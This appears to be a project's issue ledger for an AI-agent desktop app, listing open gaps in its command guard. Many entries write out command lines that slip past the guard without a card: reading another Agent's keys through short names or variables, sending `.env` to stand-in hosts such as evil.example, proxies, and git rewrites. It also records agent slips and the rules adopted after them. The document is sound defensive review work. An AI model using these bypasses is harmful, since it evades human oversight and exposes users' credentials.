- **Closed, 16 December:** the exact bytes of each file are kept before git writes and written back on a refusal; `_as_they_are` in `history_copies.py` is the one place that says what a file holds now. Tests run with the system's own line-end setting.
- **Left open by 337:** (1) not seen on the real app, only in tests and review 338's probes; (2) a file above 4 MB, or beyond 16 MB in all, is not kept: the refusal's words name it and do not say it was put back; (3) closed 16 December by brief 341; (4) review 338's notes.

## A Workspace of many small files is refused by the cloud pack as "took too long" (16 December 2026, found by brief 340; fixed the same day, VERSION 180; hosted runs still owed)

- **What:** the last check before a package leaves reads each file with a read of the limit plus one (500 MB), and the key check does the same with 25 MB. Python makes a buffer of that size for every file, however small: 122 ms a file measured here against 0.7 ms at 64 KB. About 2,000 small files pass the check's 300 seconds on a slow machine, and the package is refused.
- **How it was met:** `test_cloud_pack.py::test_a_workspace_of_two_thousand_small_files_is_packaged_in_one_ask` failed in 8 of 24 hosted runs and was taken for a flake of the machine. It was the product. Lesson: a test that fails now and then is first read as a finding.
- **The other three of the four that came and went** are the tests' own: a fixed 60-second window (the door), no wait for a stopped gateway's programs to leave its folder (the stand), a random key that sometimes reads as a second finding (the key check).
- **Owner:** brief 340, with a review by another model before merge.

## Outside a Workspace, Joyfillia's own places are not guarded against every spelling (16 December 2026, review 339 of brief 335; open, in 335's send-back)

- **What:** `own_places` reads a command's arrows and words its own way and never asks bash's reading. Outside any Workspace it is the only guard of Joyfillia's own places, so a path written as `$'…'`, or put in a name first (`f=…; echo x >$f`), is written with no card, and another Agent's keys can be read the same way. Inside a Workspace the hold asks. It was so before 335.
- **Also:** a string bash keeps to run later (`trap '…' EXIT`, `alias`, `mapfile -C`, `compgen -C`) is read as a word, so a write to an instruction file inside it raises no card. Also before 335.
- **Should-fix with it:** `sed`'s `e` command, `tar --checkpoint-action=exec=`, `./ls` judged as `ls`; the reading's cache can hold about 1 GiB under hostile lines; a 64 KiB word takes about a minute in the hook (older than 335, not in its send-back: owner the next guard brief).
- **Owner:** brief 335, send-back 1. After it: one `handed.writes(line)` for every rule and the older arrow readers removed (review 339, point 10).
- **After review 342 (16 December):** 335's send-back closed the kept-string road whole and most of the own-place road (lines that go with effect: 196 on `main` before it, 60 after, of 409 tried). **Still open, owner brief 343:** a place reached through a name or an expansion (`d=…; cat $d/profiles/<another Agent>/.env` reads that Agent's keys with no card, inside a Workspace and outside; outside, `tee`, `cp`, `touch`, `sed -i` write through such a name); a send whose program is spelled with an escape (`$'cu\x72l'`, `c\url`); programs that write with no arrow (`gunzip -f`, `tar -x`, `sqlite3 writefile`, `git difftool --extcmd`); a program made on the line and run by another spelling of its path. Not owned yet: the contents of a script that already exists in the folder are not read; plain `rm` inside the Workspace raises no delete card (the copy kept before every command is the net).

## The hosted Windows machine starts no run (met 16 December 2026; open; the Owner's)

- **What:** every run of "Joyfillia on Windows" since 15 December, 16:40 (GitHub's clock), on every branch and on `main`, ends as `startup_failure` with no job started. The last run that ran was 49483629946 (15 December, 06:57). The workflow file is unchanged since 30 November.
- **What changed in between:** the repository now answers as **private**; it was public. The orchestrator did not change it. On a private repository the hosted minutes are counted against the account (a Windows minute counts double; one run of the eight parts is roughly 250 minutes). The likely cause is the account's allowance or spending limit; it could not be read (the login lacks that permission).
- **What it costs:** the whole add-on suite has no judge (here it takes over four hours). 337's merge (`6e8e5b80e89`) was judged on its branch's run before the merge, not after. 340's "Done when" (ten hosted runs) cannot be met. 335's send-back has no hosted run.
- **Until the Owner decides:** each change is judged on its touched test files here, as before, and the board says "hosted: not run" beside it. Nothing that needs the whole suite is called done.
- **The Owner's choice:** make the repository public again (runs are free, logs are public); or keep it private and allow the minutes (a cost); or do without the hosted machine and run the whole suite here overnight before a stage closes.
- **16 December, later:** the Owner made the repository public again. A run started by hand (49609822408 on `main`) now gets as far as its first job and stops with GitHub's own words: "The job was not started because your account is locked due to a billing issue." So the cause is the account's billing, not the repository's setting. Only the Owner can clear it (GitHub, Settings, Billing). Still open.
- **16 December, the cause and the Owner's decision:** the Owner received a bill of 85.68 dollars, 92 in 100 of it from this repository: the hosted runs had been charged (free only on a public repository; a Windows minute counts double on a private one). **Decision: free options only** (ledger, 16 December). The repository is public again (read through the API on 16 December). The workflow now skips itself while the repository is private. The account stays locked until the Owner settles or disputes the bill with GitHub; until then no hosted run starts, and nothing here may be done to get around that. Before any hosted run: read the visibility first (`gh api repos/paulinmoise/Joyfillia -q .visibility`) and say it.

## A test ran real programs that reached the network (16 December 2026, brief 343's builder, on the Owner's computer; fixed on the branch, under review in 344)

- **What:** while building the differential check for sends, two test runs really ran `curl`, `wget` and `scp`: about 35 small requests with the body "x" went to example.com. No secret, no path and no file of the Owner's was in them (the builder's account; the lines are the made ones of `tests/test_bash_reads.py`). Cause: Git's bash puts the system's programs back on `PATH` even when started with an empty one, so "no program can be found" was not true.
- **Fix on the branch:** each send line empties `PATH` itself and a handler only prints which program bash would run. Review 344 is asked first of all whether any test can still reach the network.
- **Rule from now on, for briefs and reviews:** a test or a probe judges a send at the hook, never by running the line; a line run in real bash is made only of programs that cannot reach the network, and the test proves it (a handler that names the program instead of running it).

## An answer that names a `.db`, `.py` or `.log` file can get "JoyBot could not check the files" when a Company has many Agents (16 December 2026, brief 347; open, owner: brief 348)

- **What:** for a file whose kind the engine does not know as media, the engine's own path check looks at about 25 places for every Agent of the Company, and the guard causes six such checks for one answer. Measured on this computer, idle, one check: 19 ms with no Agent, 63 ms with 4, 287 ms with 20, 632 ms with 50. The check of an answer has 1 second (`guard._answer_in_time`); with about 12 Agents or more, six checks pass it and the person reads "JoyBot could not check the files named in this answer, so none of them was sent" for a file that could have been judged.
- **Safe side:** kept. Late means nothing is sent.
- **Seen how:** measured with brief 347's script on Windows and counted on Linux; **not seen on the real app** (the scratch Company has few Agents).
- **The test that fails now and then** (`test_guard_hooks.py::test_answer_a_file_of_joyfillias_own_places_the_vault_or_anothers_workspace_is_taken_out[the store]`) is the same cause plus the first-call loading of the engine's readers: with the store's case first it failed 2 of 4 on Windows, with the Vault's first 0 of 4.
- **Owner:** brief 348, approach approved 16 December: each text read once, at most 3 path checks an answer (6 today). Its builder showed the count is already the same at 4 and 50 Agents; what grows is the work inside one check, which is the engine's. By arithmetic after 348: 0.2 s with 4 Agents, 0.86 s with 20, 1.9 s with 50, so the sentence moves from about 12 Agents to about 20 on an idle computer and stays for larger Companies.
- **After brief 348 (`VERSION` 185, 17 December), measured on this computer one run after the other:** `test_no_form_on_any_road…` alone failed 1 of 5 (on `main` before: 3 of 5); the store's case first failed 1 of 4 (before: 4 of 4). Better, not mended: both tests are still bound to the clock, and both still say "could not check" when they fail. The old entry of 27 November about `test_sent_files.py` is this same cause.
- **For the Owner, not urgent (the beta's Companies are small):** for a Company of 20 Agents or more, either give the check more of its time, or accept the sentence there, or ask the engine's makers to make their check cheaper (their own send pays it three times an answer too).

## Sends and rewrites the guard has never asked about (16 December 2026, review 344, points 6 and 8; open, no owner yet)

- **Sends with no card, older than brief 343:** bash's own `/dev/tcp/…` and `/dev/udp/…` arrows, `telnet`, `socat`, `openssl s_client`, `wsl curl`, `busybox wget`, `bitsadmin`, `certutil -urlcache`, plain `wget URL`, `git fetch URL`. (`curl`, `ssh`, `nc`, `scp`, `rsync`, `ftp`, `git push`, `python -c`, `node -e`, `powershell` ask.)
- **A tracked instruction file rewritten by git with no card:** `git checkout .`, `git restore .`, `git reset --hard`, `git stash`, `git checkout -f`.
- **Files a program loads without being named** (`conftest.py`, `sitecustomize.py`, `.bashrc`) are not read by the guard.
- **Owner:** a brief after 343, which first asks whether a list can ever be the answer for sends, or whether the answer is at another layer.

## Another Agent's keys can be read by a recursive read or a Windows short name (16 December 2026, review 345; open, owner: the brief after 343)

- **A recursive read at a known data path goes with no card,** inside a Workspace, outside one and in a Loop: `grep -r KEY <data folder>/profiles`, `rg --hidden`, `find … | xargs -0 cat`. Real `grep -r` printed the made-up keys in the reviewer's scratch folder. The guard judges the path named, not what lies under it.
- **A Windows short name is not recognised:** `cat profiles/<name>/ENV~1` printed the keys; through an untold start it goes outside a Workspace.
- **Thirty-nine reads are refused with no card** on `main` and on 343's branch alike (for example `ls "$(cd "$(dirname "$0")" && pwd)"/plugins`): a person has no way to say yes. "Asks, never refuses" holds only for the door brief 343 built.
- All three are older than 343 and not claimed by it.

## What brief 343 leaves in the guard (16 December 2026, the orchestrator's own probes and the real app; open, owner: the next guard brief)

- **A pattern of fewer than three letters through a start the guard cannot place goes with no card:** `cat $X/.e*`, `cat $X/.en*`, `cat $X/c*.yaml`. It is the price of letting `ls $ROOT/*.json` go (review 345's block); `.env` spelled whole, `pro*`, `con*.yaml` and the data folder's shape (`p*/g*/.e*`) ask. No worse than before the brief, when no name was filled in at all.
- **A write whose place is a command's output gets the wrong card:** `echo hello > "$(cat where.txt)"` asks (safe), but under "outside the Workspace's folder", with the sentence "…\Evening cakes\$(cat where.txt) is outside that folder", which is not true and not readable. It should be the card "a command Joyfillia cannot read". Seen on the real app.
- **`sqlite3 file 'select …'` asks in every Workspace**, with or without an instruction file: safe, and one more card a person may meet for a harmless read.
- **The builder's count of new cards against `main`** on 3,426 recorded lines (31 outside, 26 in the Bakery, 15 in a bare Workspace) was not rerun by the orchestrator.

## A worker broke Git's bash for the whole Windows session for three minutes (17 December 2026, brief 349; mended, a rule kept)

- **What happened:** in the Windows trial of brief 349 the worker replaced the open permissions of two shared objects that every Git-bash process of the session uses, with permissions for its test box only. For about three minutes, ending 11:39 Korea time, every new Git-bash process could not start a child (`CreateFileMapping shared.5, Win32 error 5`). The orchestrator's own shell failed once in that time. Whether the Owner's open app ran a command then is not known; the app was not touched.
- **Mended:** the worker put the original open permissions back and checked; the orchestrator checked again that bash starts and forks.
- **The orchestrator's part:** the brief forbade a change to Windows' settings and to the firewall, and did not name permissions on objects shared by the whole session. It should have.
- **Rule from now on:** a trial brief names what is shared by the whole session or computer (shared objects, the session's object folders, services, the registry outside a key of its own, another program's folders) as never to be changed; a grant is added to a thing the worker made itself, and a permission is never replaced, only added to, and read back.

## The box with no network cannot carry today's shell (17 December 2026, brief 349; decided, not built)

- **Seen on this computer, by the worker and again by the orchestrator:** in a Windows box with no network capability, `git`, `curl`, `node` and `cmd` start; Git's bash and every Unix program that comes with it do not (exit `0xC0000142`), and the installed Python does not (its folder lets no box in; only an administrator can change that). Every Agent's command starts through Git's bash.
- **Not tried:** whether the box refuses the network, and whether Windows' own services send for a program in it (T2 to T4 of the brief).
- **So:** the sends of "Sends and rewrites the guard has never asked about" stay a matter for the list (ledger, 17 December); a list always trails, and a program an Agent wrote a moment ago is named by no list. That stays open and is said so on the threat model's side.
- **For the Owner, not urgent:** the two roads that could close it are both his: a second shell for boxed commands (a product change, and for PowerShell-only work a different way of running every command), or a firewall rule for a second Windows user (needs administrator rights at install).


## What brief 350 leaves in the guard (18 December 2026)

- **A search of the whole home folder is refused, not asked.** On a real install the home folder holds Joyfillia's data folder, so `grep -r word ~`, `rg TODO ~` and `cd ~ && rg TODO` are refused (review 352: 9 of its 33 home lines). No card that exists says something true about them; a new sentence is the Owner's. Owner: the orchestrator; revisit with the next batch of sentences.
- **The table of programs that walk is open at a home folder.** `Compress-Archive -Path ~`, `ugrep -r ~`, `grep --rec ~`, `7z u ~` go (`bash_reaches._WALKERS`, `_SWITCHED`). Below a folder inside the data folder every program but a looker is judged. Owner: brief 351.
- **A write with a tail after a made path gets an untrue card.** `echo x > "$(cat where.txt)"/y` still shows "outside the Workspace's folder". Owner: brief 351.
- **The kept grid of 1,638 lines can fail on a very slow machine.** The line's reading is off the 1.0 s clock since send-back 1; disk lookups stay on it (5 to 58 ms quiet). The builder saw 2 lines of about 4,900 fail once under load. It is a refusal, never a hole.
- Not rerun by the orchestrator: the builder's counts on the recorded lines (7 refusals now ask in each place).

## Sends and git rewrites review 353 found and brief 351 does not close (21 December 2026; open, owner: the brief after 351)

The same on `main`, or outside brief 351's list. A list cannot be complete (ledger, 16 December); these are its next rows.

- **A value attached to its switch is not read as part of a send:** wget's `--header="X: $K"`, `--user-agent=$K`, `-U"$K"`, `--referer=$K`; httpie's `http URL "X-Token:$K"`, `--auth=$K`; `ping -p$K host`, `nslookup -port=$K host`. The spaced forms ask.
- **A local address behind a detour goes:** `curl -x other.host:80 "http://localhost/?k=$K"`, `--proxy`, `--socks5`, `--resolve`, `--connect-to`, `http_proxy=… curl`.
- **A git ref name after a written address reaches the server:** `git fetch URL "$K"`, `git ls-remote URL "$(cat .env)"`, `git pull URL $K`.
- **Send programs the table does not name:** `socat` with `IP4-SENDTO` or `UDPLITE`, `curl telnet://…`, `xh`, `aria2c`, `drill`, `nmap`, `getent hosts`, `bitsadmin -upload`, `gawk`'s `/inet` files, `Start-BitsTransfer`.
- **Git content from elsewhere still writes an instruction file with no card:** `git checkout <branch>`, `merge`, `pull`, `rebase`, an alias kept in a config file.
- None was run for real; each was judged at the hook by the reviewer (about 1,300 lines).
- **Left by 351 itself (merged 21 December, `VERSION` 187):** `git reset --hard`, `git stash` and `git checkout -f` ask in any Workspace that holds an instruction file, also where git tracks none and where no repository holds the folder (the commit is not read; letting them go lets `git init && git fetch o && git reset --hard o/main` write over the Agent's file). A curl with a substitution in a Workspace asks on the instruction card, not the send card (the same before 351). `%AB%CD` (a cmd name of two hex letters) reads as escapes and goes. With `.git` a file, the hold renames it and git writes nothing.

## What brief 354 leaves, and ordinary lines that cost a card (30 December 2026; open, owner: the next send brief)

- **Sends still open after 354 (merged, `VERSION` 188):** a proxy set in PowerShell (`$env:HTTP_PROXY = …`) or before the session; `git -c http.extraHeader=…$K fetch`; `bitsadmin /SetType … UPLOAD`; an `/inet` file name built from parts; `nmap -iL`; any program no row of `send_roads.py` names. Git content from another branch writing an instruction file (`git checkout <branch>`, `merge`, `pull`, `rebase`, an alias in a config file) needs its own decision.
- **The card order is deliberate, not a defect:** in a Workspace a curl with a substitution heads on the instruction card and names the send under it (`guard.py` since `8fc60b08ae5`, 23 November). Left as it is.
- **Ordinary lines that ask in the Bakery on the instruction card, on `main` before 354 too** (my probe of 30 December): `awk '{print $1}' notes.txt`, `gawk -F, '{print $2}' data.csv`, `curl "http://localhost:3000/?k=$K"`, and a download saved to a made path (`curl -o "$OUT" URL`, `wget -qO "$OUT" URL`). The cost is a card on plain text work wherever a Workspace holds an instruction file. Owner: `instructions.py`. Revisit: with the stage 4 close; it wants a count of how often an Agent writes such lines.
- **On record as failing now and then under load, passing alone:** `test_own_places.py::test_ordinary_work_after_a_move_that_cannot_be_placed_goes` (30 December), beside `test_350_reads_through_a_start…` and `test_129…[substitution]`.
- **Found by review 355 and not closed (31 December; none worse than before 354 but the second):** `aria2c --input-file=.env`, `-i.env` (the row matches only the spaced words); `wget -ehttp_proxy=HOST "http://localhost/?k=$K"` (a glued `-e` hides the proxy name; with `-e use_proxy=yes` in front it asked before 354 by accident and goes now); `xh HOST < .env` and `cat .env | xh HOST`, as `http` already (a redirected stdin is the body); `Start-BitsTransfer -TransferType UploadReply`, `1`, or a variable; `socat - EXEC:'…'` and `SYSTEM:'…'` (the quoted command is not read). Not checked by anyone: PowerShell splats, `proxychains`/`torsocks`, curl's long switches cut short (`--dat`).

## Seven kept tests failed on `main` from 18 to 31 December 2026 (closed by brief 356, `VERSION` 190)

Three hand-written runs skipped the same three test files. The list of files that hold the guard is now `joybot-engine/tests/guard_files.txt`, kept true by `test_guard_files.py`; the whole suite runs after every merge that changes the guard (ledger, 1 January). Three more fail only under load and pass alone: `test_129…[substitution]`, `test_history_watch.py::test_a_call_whose_look_cannot_finish_in_time_is_held_and_a_card_says_so`, `test_sent_files.py::test_no_form_on_any_road_sends_a_refused_file_and_the_rest_arrives`.

## Found by the plans of briefs 361 to 365 (1 January 2027; open, owner: the orchestrator, with stage 3's close)

- **The engine app's own tool row still prints a refusal in the engine's words** ("BLOCKED: …") after "Show" under a reply. It is outside the plugin; brief 361 changes only our own panel and the Boss's pane.
- **The plan's own program loses a "declined" on the way:** the engine does not pass that a command was declined, so the app cannot say it. Look at it on the real app.
- **A file changed by a command** (`rm`, a converter, a build) has no proof of who changed it, so Save and share cannot name an Agent beside it (brief 362).
- **A copy with no Session cannot be merged from the screen.** `teams.py` tells the person "merge it or throw it away there" after a failed team start; brief 365 corrects the sentence. Its own brief: "Merge into the folder".
- **A worker on the person's plan shows its commands only when its turn ends** (brief 363): the plan's program hands them over then.
- **The engine killed at a bad moment (brief 364):** between a copy's removal and the store's note, the next press cannot tell whether that work was merged and says so (the fix belongs to `history_copies.py`); after the last merge and before the close, all work is in and the Session is closed by hand.
- **The pre-commit hook that all worktrees share points at a lefthook in a removed worktree** (found by 356's builder). From a shell without the tools active a commit says "Can't find lefthook" and skips the lint in silence. Until it is mended: activate the tools first, or set `LEFTHOOK_BIN` to the main checkout's own, and read the hook's lines after each commit that holds code. Mending it writes a file in `.git/hooks`: the orchestrator, when no thread is committing.
- **`start https://…` and `cmd //c start site/index.html` still cost a card** (brief 356, owner `handed.py`): too many cards, not a hole.
- **The night asks nothing about the same words on two pages** (359; ruling of 1 January): they stand twice.
- **A new Workspace with a folder has no `brain` folder until its first Memory or the first night** (359): harmless; look at it on the walk.
- **In a folder with no history no Agent uses a Library skill, and on a copy of a folder none does either** (found by 370's builder with the real functions): the engine looks for a folder's skills only beside a `.git`, and a copy is not on the trust list. So a new Workspace shows "Added" for a skill nobody uses; the Library says so (370). Being closed by brief 400 (ruling of 2 January).
- **A Memory's words can still look like Joyfillia's own at the end of a note's line** ("· The Owner corrected · 30 Dec"), and an Agent is only told which brackets are Joyfillia's (369). Marking a Memory's words on every line would be stronger; the format is pinned by a test and wants a ruling.
- **The card that merges two Memories by hand does not see that one moved to another page after the card was drawn** (369).
- **`test_the_key_check_holds_when_the_engine_removal_lets_a_key_through` fails by chance, about 1 run in 40, on `main` too** (found by 362's builder): a key whose random part holds a run of exactly 40 letters and digits is dropped with its line before the key check sees it (`health._AWS_SHAPED`). The key is still left out; the lines beside it stay. Rerun alone; a brief of its own.

## Notes of reviews 374 and 375, accepted (1 January 2027; open, owner: the orchestrator, with stage 3's close)

- **Who wrote a change (362).** Any writer between an Agent's step and its turn's end, not only the person's own hand, gets that Agent's name and sentence. Words typed while the Agent works, or the engine's own note after a step, cut the turn there: files changed before it get no sentence. The proposed line for a save can change under a press, and Save also keeps files changed by hand.
- **The night (369).** A clock set back between two notes can keep the wrong copy. The card's Merge does not look whether a page moved since it was drawn, and does not say whose Memory stays. A long recall holds about 140 letters less.
- **Copies (365).** `history_copies.bring_back_copy` calls `_copy` outside its `try`: if that refuses, a half-made copy stays and a retry is refused. A new Session's copy before its first message, and a team's while it starts, read as nobody's.
- **A team's close (364).** After a clash is settled by throwing a copy away, a second or reloaded window can say "Something went wrong". A done worker whose copy is gone stops every later press: close that Session by hand.
- **A worker's commands (363).** A command of the plan with no exit code is stored raw: printed JSON shows as empty. `curl -u name:password` is not masked, by the engine's own masking.
- **No test fails without them:** the held-copy check and the kind check in `own_words.py`, "began to write meanwhile" in `task_work.py`, `thrown_away` in `teams.whose`, `taken_in` at a bring-back.

## Named by review 376 and left, the same on `main` (1 January 2027; open, owner: the next guard brief)

- A brace bomb in a word a wrapper strips (`env -u {a,b}{a,b}… true; F=AGENTS.md; echo x > "W/$F"`) turns a refusal into a card.
- Another Workspace's file written by a heredoc or `<<<` handed to a shell, or by `perl -pi -e` with a filled-in name, asks an Agent that is no Member instead of refusing it.
- `gcp -s` and `mount --bind` make links the guard does not follow.
- Lines whose place is a name never set (`mv "$FILE" x/`, `chmod +x "$SCRIPT"`, `tar -C "$DEST"`, `git -C "$REPO" checkout`) ask since 367, and are refused in a Loop's run: the price of the rule, by the ruling of 1 January.

## Named by reviews 366 and 377 and by briefs 367 and 368, and left (1 January 2027; open, owner: the next guard brief)

- **A skill the engine puts into a prompt itself is not checked** (`cron/scheduler_prompt.py`, `gateway/session_kanban.py`). No schedule of ours can name one, held by `test_skill_use.py`; a Task made with one is refused, by the tool and by the engine's command line (brief 380). Left: a Task already on the board that names one (our app never made one; an Agent may have), a schedule a person edits with the engine's own command line, and a person's own `/name`: accepted.
- **Voice conversation reads an answer's `CHANGED:` and `SAVE:` lines aloud:** it takes the kept text, not the drawn one (brief 379). A brief of its own, outside the plugin.
- A skill may be changed in the moment between the check and the reading of it.
- **An honest line that looks like a password is refused in a file Agents follow** (`password: kept in the Vault`, `Authorization: Bearer YOUR_TOKEN`; 13 of review 378's 25), also as a line that only stands beside the change. The engine would hide it on the card, so there is no card to show; the Agent is told to say it as a sentence.
- `Start-Process run.cmd -Wait; cp a.txt run.cmd` goes, the same on `main`. `start https://…/a.png` goes where it asked; so does `curl` of it.
- No test fails without them: the Library's one reading of changed skills, the line-end rule when a skill is added over the same one, either half of the link rule in `skill_use.py` alone.
- A script can write a skill or an instruction file with no question; a Library skill is then caught at its next use, an instruction file is not.
- A new file written through a linked skills folder asks nothing (`sort -o s/new/SKILL.md`): only what exists is followed.
- The engine's `patch` may match slightly other text than the `-` lines on the card.
- The Approval window does not hold Allow until long words were scrolled.
- `<` from another Workspace is held as a write, written whole (as before) or filled in (367). A link made straight to another Workspace is held even when it is only read through.
- `PATH` changed off the line (a sourced file, `printf -v`) lets `start` run the project's own `./start`: the same trust as `cat`. `start setup` and `cmd //c ".\setup"` run a `setup.cmd` nobody read. `saps bash -ArgumentList made.sh -WorkingDirectory sub` goes though it runs another folder's file, and `start made.sh; cp a.txt made.sh` goes though the copy may land first (`start ./made.sh; …` asks): both tried on 1 January, both the same on `main`.
- `test_the_key_check_holds_when_the_engine_removal_lets_a_key_through` fails for about 2 of 100 of its made-up keys.

## Notes of review 381, left (1 January 2027; open, owner: the orchestrator)

- **The card's own number can be hidden:** the words of a change that end in `password =`, `API_KEY=` or `Authorization:` make the engine draw `Request ***` under them. The words stay whole, and no screen reads that line.
- **With Low off, or off Windows, code an Agent runs (`execute_code`) can call the engine's own board and make a Task that names a skill,** with no card. Same before 380.
- **A print with an untold value asks where it only filters** (`awk -v m="$M" '$2==m {print > "month.csv"}'`, outside a Workspace): a card too many, not a hole.

## Found by the run on Windows of 1 January 2027 (closed on the joined copy)

- **An archived copy was never listed on Windows (brief 365).** The engine hands git the archive's words as text, so on Windows each line ends in `\r\n`, and our reader took the first line for another's. Ten tests failed on Windows and none on Linux. Mended, with a test of both line ends that runs everywhere.

## Found by the walk of 190 on the real app (1 January 2027)

None is new in `VERSION` 190. Owner of all: the orchestrator; briefs 397 and 398.

- **The preview stays white when a Session is opened again with Preview open** (2 of 2, seen in the window itself, not only in a picture taken by script). Its reload button does not help; closing the preview and opening it does.
- **The preview's top row runs off the edge** at a window of 1690: "Comment", "Share", the full-size and the close buttons are cut off or out of sight.
- **"Prompt failed: Joyfillia does not allow this from its window."** comes up when a second worker's report arrives while the Boss is at work. The app asks to redirect the running turn (`session.redirect`), which the window's door refuses; the report is then queued, so nothing is lost, but the message is wrong and stays on screen.
- **An Agent still credits the Owner with a Memory's own words.** A Memory ending "(Evening cakes, the Owner corrected this, 2026-12-30)" was told as the Owner's correction, though 369's first line says only the last brackets are Joyfillia's. Words in front are not enough: the Memory's words need a mark of their own on every line.
- **Right after `/compress` is typed, the engine's inner summary stands in the chat as the Agent's words,** until the Session is opened again. Whether a shortening the engine does by itself shows it too was not seen.
- **Small:** the preview and the files panel still say "2 files changed" after a save (the foot counts what the Agent changed in the whole conversation, `changedFiles` in `work.ts`; it should ask the folder's history: a small brief of its own); "Rename or delete prompts" shines through a tall message box; "NEXT" is drawn over the first word of a waiting report; the close-all question repeats the whole job as its title; Ctrl+K then Escape over the prompts window leaves the focus behind it.
- **A Session keeps the model it was made with.** For a test on a free model use new Sessions only: an old Session of the Boss went on with the paid one (8 calls, $0.0048, on the Owner's key, the orchestrator's slip).

## Named by 384 to 396 and their reviews, and left (2 January 2027, `VERSION` 191; open, owner: the orchestrator)

Nothing here loses work in everyday use; where it could, it says so.

- **A copy's work that its list does not show.** Saves made in a copy on no branch, and then left, go with the copy when it is thrown away. A stash or a second branch made in a copy is kept, but no screen shows it (384, review 390 N4).
- **The list of copies does not walk.** A broken `.git` inside a copy reads "Nothing new" there, while a merge keeps the copy (390 N2). The panel's count of keys can also be too low (388). A team's panel says "perhaps because something is using its files" for a copy that is kept for another reason the merge did say (395 N2).
- **Between the last look and the act** lie a few milliseconds for a send, and about a quarter of a second while git itself writes 5,000 files. A file made in that time by another program can be written over (391; the same in every merge).
- **Locks not looked at:** one held by a git inside Windows' own Linux, one on a shared drive (always counts as held), and `HEAD.lock` and the others beside the branches (384).
- **A merge tells a stranger's saves by two signs only.** A save the person made on another branch of theirs after the copy was made, and not online, counts as the copy's own (393). With the copy's record emptied twice on purpose, an unfinished branch can be merged in silence (396 N4, contrived). A copy brought back from the archive whose record ran out after 90 days may be refused though its saves are its own; back on its own branch it merges (396 N5).
- **Saves that somebody else merged in with "Get the latest"** are not offered for bringing back (391, the ruling's own words).
- **Line ends:** hidden saves made before 191 come back by the folder's own settings, as before. "Bring them back" refuses while `.git/info/attributes` holds any rule, and says it "changes files" also for a rule that does not (396 N3). Links come back as plain files where git's `core.symlinks` is off, as Git for Windows sets it.
- **Keys:** an Agent's own push card does not say that a save holds keys; values of the Vault and keys written in a PDF's own font codes are not matched (388). When the online main line is not on this computer, a new branch is looked at from its first save, so keys already online are asked about again (392, point 5).
- **Sharing needs git 2.31 or later** (an older one should fail, not send elsewhere; not run). "Get the latest" in a folder that holds only part of its history stops part-way, before 191 too (394).
- **A folder with saves that stands on an empty new branch** (`git switch --orphan`) says "This folder has no history yet." Untrue, nothing lost (395 N1).
- **No test fails without them:** the names drawn in `merge_writes._named`, the refusal "in the way" (`merge_writes.py`), the `changes` door calling `as_shown`, the clash names (`SaveAndShare.tsx`), `history_back.let_in` putting key files first, a file at a pointer's place counted as left out (`history_copies.py`), `one.exact and` in `history.py`.
- **Small mends made after review 396** (a rules file longer than 1 MiB counts as set; a hidden save is kept when rules came while it was written back; a copy that holds read-only files can be thrown away on Windows) are read by another model with 357's review.

## Found by the run of 191 on Windows (1 and 2 January 2027; closed)

- **A copy that held a folder with a history of its own could not be thrown away on Windows,** and the reason given was false ("something on this computer is using its files"): git keeps its saves read-only, and our removal did not expect that. Mended. Linux's tests could not see it.
- Eight tests held only on other systems or by the clock. Of note: **on this computer `git.exe` is a small starter; ending it leaves the real git at work.** The app ends the whole tree of programs; a test that ends git must too.
- **Seen on the walk, small:** the throw-away question on a Session's strip does not name a folder with its own history (the sentence after a merge does); the strip says "Nothing changed yet" while a new file stands in the copy, until it is looked at again; words typed while a copy is being made are lost; the engine's own line above the message box keeps old counts after a share.

## Found by 398's builder by reading (2 January 2027; open, owner: the orchestrator)

- **Two Memories of Agents, each holding one of the engine's own `<memory-context>` tags, hide every recalled line between them from every Agent,** an Owner's correction too: the engine cuts from tag to tag (`agent/memory_context.py:15`). Closed by brief 398 (`VERSION` 193).
- ~~`brain_search` gives a Memory's words without drawing hidden signs.~~ Closed in `VERSION` 193: it gives the words as the line does (`recall.words`).
- **A note's line in the folder still ends with who and when** (`notes.line`): putting them first needs a way to read the pages already written, which a person edits by hand. Wants a ruling.

## Found by review 401 beside its job (2 January 2027; open, owner: the orchestrator)

- **Two older buttons make a first save without saying so first:** "On a copy" in a folder with no history (told only afterwards, `session_copies.py`), and "Start keeping its history" (its words do not speak of a save). A team's start and, with brief 400, the Library say it first. Wants the same sentence (`i18n/en/firstSave.ts`) in a small brief after 400 is merged.

## Found by review 399 in the mends after 396 (2 January 2027; open, owner: the orchestrator)

- **Closed by `VERSION` 192. Was on `main` in 191: when the removal of a copy stops half-way, git could reset the Workspace.** The removal there took the copy's `.git` file among the first; the "bring back what was deleted" that follows then finds the Workspace's own history, and edits made in the Workspace since the merge began would be lost. It needs a file that cannot be deleted after the whole folder could be moved, which is rare. The orchestrator's own mend caused it.
- **Left, as on `main`:** when a stopped removal also cannot move the copy back, or the computer stops in the middle, a hidden folder `.worktrees/.<name>.removing` stays: it is not listed, cannot be thrown away from the screen, and its name stays taken. The Workspace is safe. Wants a look at each start that finishes or undoes it.
- **Small:** "Undo all", then "Bring them back", answers as a plain success when it kept the hidden save because git's rules changed meanwhile: nobody is told that bytes may differ.

## Found by 357's builder by reading (2 January 2027; open, owner: brief 357)

- **`curl -d @.env http://localhost evil.example` goes with no question, on `main` today:** once one address has `://`, a second one without it is not looked at. Being closed in brief 357.
- **`bash<x.sh` (no space before the arrow) goes with no question, on `main` today,** where `bash < x.sh` gets the "cannot read" card: the reader takes the whole of it for the program's name. The same for any program that runs what it is fed. By reading, not tried yet. Being closed in brief 357.
- **A `cd` with an arrow stuck to it is not followed:** `cd<n ../.. && rm -rf x` is judged from the folder before the `cd`. As on `main`; for the next guard brief. `bash_reaches.py:213` too reads only the words as written.
- **The hold on a folder does not see the place in `>o cp a ../x` and `<f cp a ../x`** (it does in `2>o cp a ../x`): a reader that splits at the arrow cannot tell it from the text of a here-document. As on `main`; for the next guard brief.
- **A page written by `cat<< EOF` or `cat<<\EOF` (the arrow stuck to the program), or with `((` in the command, may newly ask** when a line of its text starts with a tag: the text is not known for text there. The usual `cat > f <<EOF` is not touched. To try in 357's run.
- **Debt: `handed.py` grows by 21 lines** (2,228 before), so that the one lexer can say which arrows stood outside quotes. `handed._redirected` and `outside._road` still guess arrows from a word's text; reading them by the marks would let lines go that ask today. Revisit when `handed.py` is split.

- **On `main` today: data sent with GET (or HEAD, OPTIONS, a method of one's own) written beside it goes with no question** (`curl -X GET -d @.env https://…`, `wget --method=GET --body-file=.env …`, `irm -Method Get -InFile .env …`, `http GET https://… f@.env`). Tried at the hook by 357's builder. Older than 357; being closed in it (ledger, 2 January).
- **`http -a \\<x HOST` (an escaped arrow in a password) newly asks after 357:** a card for nothing, left.

